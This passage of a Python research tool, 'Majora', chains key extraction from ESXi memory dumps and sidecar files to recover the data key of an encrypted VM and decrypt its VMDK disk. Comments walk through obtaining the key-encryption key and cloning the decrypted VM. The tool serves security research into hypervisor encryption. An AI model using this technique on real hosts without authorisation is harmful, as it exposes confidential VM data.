    print_verbose(args, "Obtained decrypted vmfd key blob of '{}'".format(decrypted_vmfd_blob))
    
    # The decrypted blob will contain another keystring; here, we parse out
    # this keystring into the respective key
    sidecar_key_two = parse_sidecar_two_keystring(args, decrypted_vmfd_blob)
    if 0 == len(sidecar_key_two):
        raise Exception("Failed to obtain sidecar key two. Cannot continue...")
    print_verbose(args, "Obtained sidecar key two of '{}' ('{}' bytes)".format(
        sidecar_key_two.hex(),
        len(sidecar_key_two)))
    
    return sidecar_key_two
    
    
# An additional helper for extracting the DEK, to keep things clean
def extract_dek_helper(args: argparse.Namespace, sidecar_key_two: bytes):
    dek = b""
            
    # With sidecar key two (an XTS key), we can finally extract the
    # true data encryption key (the DEK), which exists within the encrypted
    # data blob of the VMFD file (which itself exists at an offset in the VMFD
    # file). Below, we temporarily decrypt the VMFD data blob into a python
    # tempfile, subsequently extracting the DEK from said file
    print_verbose(args, "Searching for encrypted DEK in sidecar file '{}'".format(args.vmfd_path))
    with tempfile.TemporaryFile() as tf:
        with open(args.vmfd_path, "rb") as f:
            # Skip to the encrypted data blob
            f.seek(VMFD_SIDECAR_ENCRYPTED_DATA_BLOB_OFFSET)
            
            # XTS decryption requires sectors; here, we grab
            # the first sector number, which is simply the
            # offset divided by a 512-byte sector size
            sector_number = int(VMFD_SIDECAR_ENCRYPTED_DATA_BLOB_OFFSET / XTS_SECTOR_SIZE_BYTES)
            
            # Iteratively decrypt, read, and write to our tempfile
            # until we are finished decrypting the sidecar's
            # encrypted data blob
            print_verbose(args, ""
                "Attempting to decrypt sidecar "
                "file '{}' with XTS key '{}'...".format(args.vmfd_path, sidecar_key_two.hex()))
            while True:
                ciphertext = f.read(XTS_SECTOR_SIZE_BYTES)
                
                # Terminate early when done
                if 0 >= len(ciphertext):
                    print_verbose(args, ""
                        "Done decrypting sidecar file '{}' "
                        "with XTS key '{}'...".format(args.vmfd_path, sidecar_key_two.hex()))
                    break 
                    
                # Translate the tweak into a byte string so it can be
                # used in our helper function
                tweak = sector_number.to_bytes(16, "little")
                
                # Do the actual XTS decryption
                plaintext = do_aes_xts_decrypt(args, sidecar_key_two, tweak, ciphertext)
                
                # Write the plaintext to the tempfile
                tf.write(plaintext)
                
                # Read the next sector
                sector_number += 1
                    
        # By this point, the sidecar's encrypted blob should have been
        # decrypted into our tempfile, but let's do some validation
        # by checking for an expected string at a known offset
        tf.seek(SIDECAR_XTS_IDENTIFIER_OFFSET)
        xts_identifier = tf.read(SIDECAR_XTS_IDENTIFIER_SIZE)
        
        # Output some helpful debug regarding the status of our
        # decrypted sidecar
        if SIDECAR_XTS_IDENTIFIER not in xts_identifier:
            print_verbose(args, 
                "Did not find XTS identifier ('{}') in '{}'".format(
                    SIDECAR_XTS_IDENTIFIER, xts_identifier))
            
        # If we did find our identifier, extract the key from the known
        # offset
        else:
            print_verbose(args, "" 
                "Found expected XTS identifier ('{}') in '{}'".format(
                    SIDECAR_XTS_IDENTIFIER, xts_identifier))
                    
            # The actual 64 byte data encryption key begins at 0x1015
            tf.seek(SIDECAR_XTS_KEY_OFFSET)
            dek = tf.read(SIDECAR_XTS_KEY_SIZE)
            
            print_verbose(args, "Obtained DEK of '{}' ('{}' bytes)".format(dek.hex(), len(dek)))
    
    return dek
    
    
# Extract the DEK
def extract_dek(args: argparse.Namespace):
    dek = b""
    sidecar_key_one = b""
    sidecar_key_two = b""
    
    # Use a try/except block to mirror a "goto" behavior
    try:
        # If we do not obtain a valid KEK, we cannot continue
        kek = extract_kek(args)
        if 0 == len(kek):
            raise Exception("Failed to find valid KEK. Cannot continue...")
            
        # If we do not obtain a valid sidecar key one, we cannot continue
        sidecar_key_one = extract_sidecar_key_one(args, kek)
        if 0 == len(sidecar_key_one):
            raise Exception("Failed to find valid sidecar key one. Cannot continue...")
            
        # If we do not obtain a valid sidecar key two, we cannot continue
        sidecar_key_two = extract_sidecar_key_two(args, sidecar_key_one)
        if 0 == len(sidecar_key_two):
            raise Exception("Failed to find valid sidecar key two. Cannot continue...")
            
        dek = extract_dek_helper(args, sidecar_key_two)
        if 0 == len(dek):
            raise Exception("Failed to find valid data encryption key. Cannot continue...")
            
    # Print whatever exception message led to a failure
    except Exception as e:
        print(e)    
        
    return dek
    
    
# Based on parsed arguments, run majora encryption
def run_majora_encryption(args: argparse.Namespace, dek: bytes):
    retval = 0
    
    # Prepare a default outfile path:
    outfile_path = "encrypted_{date:%Y-%m-%dT%H%M%S}.vmdk".format(
        date=datetime.datetime.now())
    
    # Get the supplied outfile path, if one exists
    if (None != args.outfile) and (0 != len(args.outfile)):
        outfile_path = args.outfile
        
    # Do the encryption
    xts_encrypt_file(args, dek, args.disk_path, outfile_path, args.max_bytes, args.threads)
        
    return retval
    
    
# Based on parsed arguments, run majora decryption
def run_majora_decryption(args: argparse.Namespace, dek: bytes):
    retval = 0
    
    # Prepare a default outfile path
    outfile_path = "decrypted_{date:%Y-%m-%dT%H%M%S}.vmdk".format(
        date=datetime.datetime.now())
    
    # Get the supplied outfile path, if one exists
    if (None != args.outfile) and (0 != len(args.outfile)):
        outfile_path = args.outfile
        
    # Do the decryption
    xts_decrypt_file(args, dek, args.disk_path, outfile_path, args.max_bytes, args.threads)
        
    return retval
    
    
# Based on parsed arguments, run majora
def run_majora(args: argparse.Namespace):
    retval = -1
    
    # Prepare and extract arguments for appropriate operation
    dek = extract_dek(args)
    
    # If we did not obtain a valid DEK, we cannot continue
    if 0 == len(dek):
        print_verbose(args, "Failed to find valid DEK. Cannot continue...")
        
    # Otherwise, based on arguments, perform either
    # decryption or encryption
    else:
        # Encrypt
        if args.encrypt:
            print_verbose(args, "Running majora encrypt...")
            retval = run_majora_encryption(
                args,
                dek)
            
        # Decrypt
        elif args.decrypt:
            print_verbose(args, "Running majora decrypt...")
            retval = run_majora_decryption(
                args,
                dek)
        
        # Do nothing (for example, such as when `--dry_run`
        # is supplied)
        else:
            print_verbose(args,
                "Neither encrypt nor decrypt were specified. "
                "Nothing to do...")
            retval = 0
    
    return retval
    
    
############################################################
#
# Main
#
############################################################
def main():
    retval = -1
        
    # Handle argument parsing and grab user inputs
    parser = handle_argparse()
    args = parser.parse_args()
    
    # Run majora
    retval = run_majora(args)    
    
    return retval
    
    
if __name__ == "__main__":    
    retval = main()
    
    sys.exit(retval)
    

############################################################
#
# Tips and more
#
############################################################
#
########################################
# 
# The "Key Encryption Key" (KEK)
#
########################################
#
####################
#
# Obtaining the KEK
#
####################
# Assuming host system access, one can obtain the KEK via the below
# process
#
# 1. Dump the memory of the ESXI host to a file, let's call it 
#    `snapshot.vmem` (for testing purposes, you can set up your
#    lab to have your ESXI host itself virtualized, then simply
#    take a live snapshot of your ESXI host, hence the filename 
#    used here)
#
# 2. Use your ESXI host's native `crypto-util` to obtain the key
#    ID for your targeted encrypted virtual machine (VM). For example,
#   
#    ```
#    # Do not provide the `-flat.vmdk` file, this is the "small"
#    # text file we want to use here
#    crypto-util disk describe <path_to_vmdk_file.vmdk>
#    ```
#    
#    The above may yield something like:
#
#       `vmware:key/fqid/<VMWARE-NULL>/pykmip/1`
#
#    Consider this string your "key ID" 
#
#    Assuming the encrypted VM has been powered on at least once during
#    the lifecycle of the ESXI host, it's respective key will exist in
#    a corresponding physical memory dump. One can verify this using
#    the `crypto-util` on the ESXI host. For example,
#
#    ```
#    crypto-util keys iskeyincache 'vmware:key/fqid/<VMWARE-NULL>/pykmip/1'`
#    ```
#
#    The above may yield something like:
#
#       `YES`
#    
#    Indicating the key is indeed cached (in the ESXI host's memory)
# 
# 3. Use Majora (see `--help`) to extract the KEK from memory by
#    supplying `snapshot.vmem` and `vmware:key/fqid/<VMWARE-NULL>/pykmip/1`
#    as appropriate arguments. For example,
#   
#    ```
#    # Do not provide the `-flat.vmdk` file, this is the "small"
#    # text file we want to use here
#    python3 ./majora.py <...> --physmem_dump_path ./snapshot.vmem
#    --key_id_string 'vmware:key/fqid/<VMWARE-NULL>/pykmip/1'
#    ```
# 
#    The above may yield something like the following 64 character (
#    for the 32 byte key) output:
#
#    "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"
#
#    Consider this string your "KEK" (to be supplied to majora as
#    the `--kek` argument).
#
####################
#
# Background
#
####################
# In the context of Majora, the KEK represents one of two primary
# keys used during VM encryption processes, especially as it relates to
# disk encryption.
#
# Fundamentally, this KEK is used by the host system (i.e. the ESXI host
# to encrypt a second key (albeit through a bit of a roundabout process)
# known as the data encryption key (DEK). Notably, the KEK only ever
# exists in "host memory," and although one might be fooled into
# considering this secure; countless vulnerablities (considered outside
# the scope of this file) have demonstrated this is simply not the case.
# With VM-breakout (i.e., a guest breaking out of its isolated computing
# environment and gaining host access) capabilities, potentially malign
# hosts (i.e., an Infrastructure-as-a-Service (IaaS) provider either
# intentionally or unintentionally allows malign access to their host)
# and other threats, we hope to demonstrate the fallacy of this "secure"
# two-key model. Ultimately, we argue this two key model adds little
# security benefit but increases computing costs and latency.
#
#
########################################
# 
# The "Data Encryption Key" (DEK)
#
########################################
#
####################
#
# Obtaining the DEK
#
####################
#
####################
#
# Background
#
####################
# The DEK is the key responsible for performing encryption (or
# decryption) of actual disk sectors (via AES-XTS).
#
#
########################################
# 
# The "Decrypted Clone"
#
########################################
# Note that a decrypted vmdk can be used to create a "decrypted clone"
# of the originally encrypted VMDK.
# 
# For example, to recreate the originally encrypted VM VM, one should
# just select "use existing disk" when creating a new VM (ensuring the
# vmdk ends with `-flat.vmdk`). It is also important to recreate the .vmdk
# file (not the -flat.vmdk file) from the encrypted VM, but removing the
# encrypted segments, i.e. the below file:
# 
# [root@localhost:/vmfs/volumes/690d7876-1a3c413c-252e-000c291eb286] cat ./encrypted-vm.vmdk 
# # Disk DescriptorFile
# version=1
# encoding="UTF-8"
# CID=235a4312
# parentCID=ffffffff
# createType="vmfs"
# 
# # Extent description
# RW 83886080 VMFS "encrypted-vm-flat.vmdk"
# 
# # The Disk Data Base 
# #DDB
# 
# ddb.adapterType = "lsilogic"
# ddb.geometry.cylinders = "5221"
# ddb.geometry.heads = "255"
# ddb.geometry.sectors = "63"
# ddb.longContentID = "f9cc8c655d3ff9717b2b29f3235a4312"
# ddb.thinProvisiond = "1"
# ddb.toolsInstallType = "4"
# ddb.toolsVersion = "11360"
# ddb.uuid = "60 00 C2 97 07 bc 50 27-8a e2 e0 49 8f 0b f6 15"
# ddb.virtualHWVersion = "14"
#
#
########################################
# 
# The Implications
#
########################################
#
####################
#
# tldr;
#
####################
#
# Infrastructure-as-a-service (IaaS) or hypervisor-assisted whole-disk encryption 
# provides only the illusion of security in the modern computing era, guaranteeting 
# neither confidentiality, integrity, nor accessibility, but necessarily reducing
# portability and throughput.
# 
####################
#
# Details
#
####################
#
# For more detail, please read our academic works, when available.
# 
